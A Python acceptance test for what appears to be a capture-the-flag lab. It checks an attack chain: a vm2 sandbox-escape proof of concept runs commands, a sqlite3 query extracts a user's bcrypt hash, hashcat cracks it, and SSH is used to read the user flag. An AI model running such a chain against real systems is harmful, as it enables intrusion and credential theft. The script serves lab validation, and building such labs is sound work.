#!/usr/bin/env python3
"""Verify the player-facing Web-to-User path using the shared acceptance helpers."""
from __future__ import annotations

import attack_chain


def require(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)


def main() -> None:
    identity = attack_chain.run_editor(attack_chain.upstream_payload("id -un"))
    require(identity.strip() == "svc", "the real vm2 sandbox escape did not execute as svc")
    print("PASS: upstream vm2 3.9.16 CVE PoC escapes to the svc process.", flush=True)

    query = "sqlite3 /var/www/contact/tickets.db \"SELECT password FROM users WHERE username='joshua';\""
    hash_value = attack_chain.run_editor(attack_chain.upstream_payload(query)).strip()
    require(hash_value == attack_chain.EXPECTED_HASH,
            "the inactive Contact SQLite database did not yield the expected bcrypt hash")
    print("PASS: the inactive Contact SQLite database yielded Joshua's bcrypt hash.", flush=True)

    recovered_password = attack_chain.crack_hash(hash_value)
    print("PASS: Hashcat mode 3200 recovered the SSH password.", flush=True)

    client = attack_chain.connect_ssh(recovered_password)
    try:
        output, error, status = attack_chain.ssh_command(client, "cat /home/joshua/user.txt")
        require(status == 0 and output.strip() == attack_chain.USER_FLAG,
                "SSH joshua did not return the exact User Flag: " + error[-500:])
    finally:
        client.close()
    print("PASS: SSH joshua returned the exact User Flag.", flush=True)


if __name__ == "__main__":
    main()
